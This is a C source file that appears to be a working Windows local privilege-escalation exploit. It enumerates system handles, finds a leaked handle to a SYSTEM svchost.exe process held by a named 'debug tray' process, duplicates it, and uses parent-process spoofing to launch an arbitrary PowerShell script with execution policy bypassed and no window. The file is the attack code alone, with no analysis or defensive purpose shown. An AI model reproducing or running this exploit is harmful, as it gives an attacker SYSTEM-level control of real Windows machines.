#define WIN32_LEAN_AND_MEAN
#define _WIN32_WINNT 0x0601
#include <windows.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>

typedef LONG NTSTATUS;
typedef NTSTATUS (NTAPI *QUERY_SYSTEM_INFO)(ULONG, PVOID, ULONG, PULONG);
typedef struct {
    PVOID object;
    ULONG_PTR owner_pid;
    ULONG_PTR value;
    ULONG granted_access;
    USHORT backtrace_index;
    USHORT object_type;
    ULONG attributes;
    ULONG reserved;
} HANDLE_ENTRY;
typedef struct {
    ULONG_PTR count;
    ULONG_PTR reserved;
    HANDLE_ENTRY entry[1];
} HANDLE_TABLE;

static int spawn_system(HANDLE parent, DWORD pid, const char *script_path) {
    SIZE_T bytes = 0;
    InitializeProcThreadAttributeList(NULL, 1, 0, &bytes);
    LPPROC_THREAD_ATTRIBUTE_LIST attrs = (LPPROC_THREAD_ATTRIBUTE_LIST)malloc(bytes);
    if (!attrs || !InitializeProcThreadAttributeList(attrs, 1, 0, &bytes)) {
        fprintf(stderr, "InitializeProcThreadAttributeList failed: %lu\n", GetLastError());
        return 0;
    }
    if (!UpdateProcThreadAttribute(attrs, 0, PROC_THREAD_ATTRIBUTE_PARENT_PROCESS,
                                    &parent, sizeof(parent), NULL, NULL)) {
        fprintf(stderr, "UpdateProcThreadAttribute failed: %lu\n", GetLastError());
        DeleteProcThreadAttributeList(attrs);
        free(attrs);
        return 0;
    }
    wchar_t script[MAX_PATH], command[1024];
    if (!MultiByteToWideChar(CP_ACP, MB_ERR_INVALID_CHARS, script_path, -1,
                             script, MAX_PATH)) {
        fprintf(stderr, "Invalid or overly long script path: %lu\n", GetLastError());
        DeleteProcThreadAttributeList(attrs);
        free(attrs);
        return 0;
    }
    int command_len = swprintf(command, 1024,
        L"powershell.exe -NoProfile -ExecutionPolicy Bypass -File \"%ls\"", script);
    if (command_len < 0 || command_len >= 1024) {
        fprintf(stderr, "Script command line is too long\n");
        DeleteProcThreadAttributeList(attrs);
        free(attrs);
        return 0;
    }
    STARTUPINFOEXW startup = {0};
    PROCESS_INFORMATION child = {0};
    startup.StartupInfo.cb = sizeof(startup);
    startup.lpAttributeList = attrs;
    BOOL ok = CreateProcessW(L"C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
                    command, NULL, NULL, FALSE,
                    EXTENDED_STARTUPINFO_PRESENT | CREATE_NO_WINDOW,
                    NULL, NULL, &startup.StartupInfo, &child);
    if (!ok) {
        fprintf(stderr, "CreateProcessW with SYSTEM parent PID %lu failed: %lu\n", pid, GetLastError());
    } else {
        printf("Spawned PID %lu with parent SYSTEM svchost PID %lu\n", child.dwProcessId, pid);
        WaitForSingleObject(child.hProcess, 15000);
        DWORD code = 0;
        GetExitCodeProcess(child.hProcess, &code);
        printf("Child exit code: %lu\n", code);
        CloseHandle(child.hThread);
        CloseHandle(child.hProcess);
    }
    DeleteProcThreadAttributeList(attrs);
    free(attrs);
    return ok != 0;
}

int main(int argc, char **argv) {
    if (argc != 3) {
        fprintf(stderr, "Usage: %s <debug_tray_pid> <absolute_script_path>\n", argv[0]);
        return 2;
    }
    DWORD tray_pid = (DWORD)strtoul(argv[1], NULL, 10);
    HANDLE tray = OpenProcess(PROCESS_DUP_HANDLE | PROCESS_QUERY_LIMITED_INFORMATION,
                              FALSE, tray_pid);
    if (!tray) {
        fprintf(stderr, "OpenProcess(tray %lu) failed: %lu\n", tray_pid, GetLastError());
        return 1;
    }
    HMODULE ntdll = GetModuleHandleA("ntdll.dll");
    QUERY_SYSTEM_INFO query = (QUERY_SYSTEM_INFO)GetProcAddress(ntdll, "NtQuerySystemInformation");
    if (!query) { fprintf(stderr, "NtQuerySystemInformation unavailable\n"); return 1; }
    ULONG capacity = 1024 * 1024, needed = 0;
    void *buffer = NULL;
    NTSTATUS status;
    for (;;) {
        buffer = malloc(capacity);
        if (!buffer) { fprintf(stderr, "malloc failed\n"); return 1; }
        status = query(64, buffer, capacity, &needed); /* SystemExtendedHandleInformation */
        if (status == 0) break;
        free(buffer);
        buffer = NULL;
        if ((ULONG)status != 0xC0000004 || capacity >= 64 * 1024 * 1024) {
            fprintf(stderr, "NtQuerySystemInformation failed: 0x%08lx\n", (ULONG)status);
            return 1;
        }
        capacity = needed > capacity ? needed + 65536 : capacity * 2;
    }
    HANDLE_TABLE *table = (HANDLE_TABLE *)buffer;
    printf("Inspecting %llu system handles, tray PID %lu\n",
           (unsigned long long)table->count, tray_pid);
    int found = 0;
    for (ULONG_PTR i = 0; i < table->count; i++) {
        HANDLE_ENTRY *e = &table->entry[i];
        if (e->owner_pid != tray_pid) continue;
        if ((e->granted_access & (PROCESS_CREATE_PROCESS | PROCESS_QUERY_LIMITED_INFORMATION)) !=
            (PROCESS_CREATE_PROCESS | PROCESS_QUERY_LIMITED_INFORMATION)) continue;
        HANDLE duplicated = NULL;
        if (!DuplicateHandle(tray, (HANDLE)e->value, GetCurrentProcess(), &duplicated,
                             0, FALSE, DUPLICATE_SAME_ACCESS)) continue;
        DWORD target_pid = GetProcessId(duplicated);
        if (target_pid && target_pid != tray_pid) {
            char image[MAX_PATH] = {0};
            DWORD length = sizeof(image);
            if (QueryFullProcessImageNameA(duplicated, 0, image, &length)) {
                printf("Candidate handle=0x%llx access=0x%08lx target_pid=%lu image=%s\n",
                       (unsigned long long)e->value, e->granted_access, target_pid, image);
                const char *basename = strrchr(image, '\\');
                basename = basename ? basename + 1 : image;
                if (_stricmp(basename, "svchost.exe") == 0) {
                    found = 1;
                    int okay = spawn_system(duplicated, target_pid, argv[2]);
                    CloseHandle(duplicated);
                    free(buffer);
                    CloseHandle(tray);
                    return okay ? 0 : 1;
                }
            }
        }
        CloseHandle(duplicated);
    }
    free(buffer);
    CloseHandle(tray);
    if (!found) fprintf(stderr, "No inherited SYSTEM svchost handle found\n");
    return 1;
}
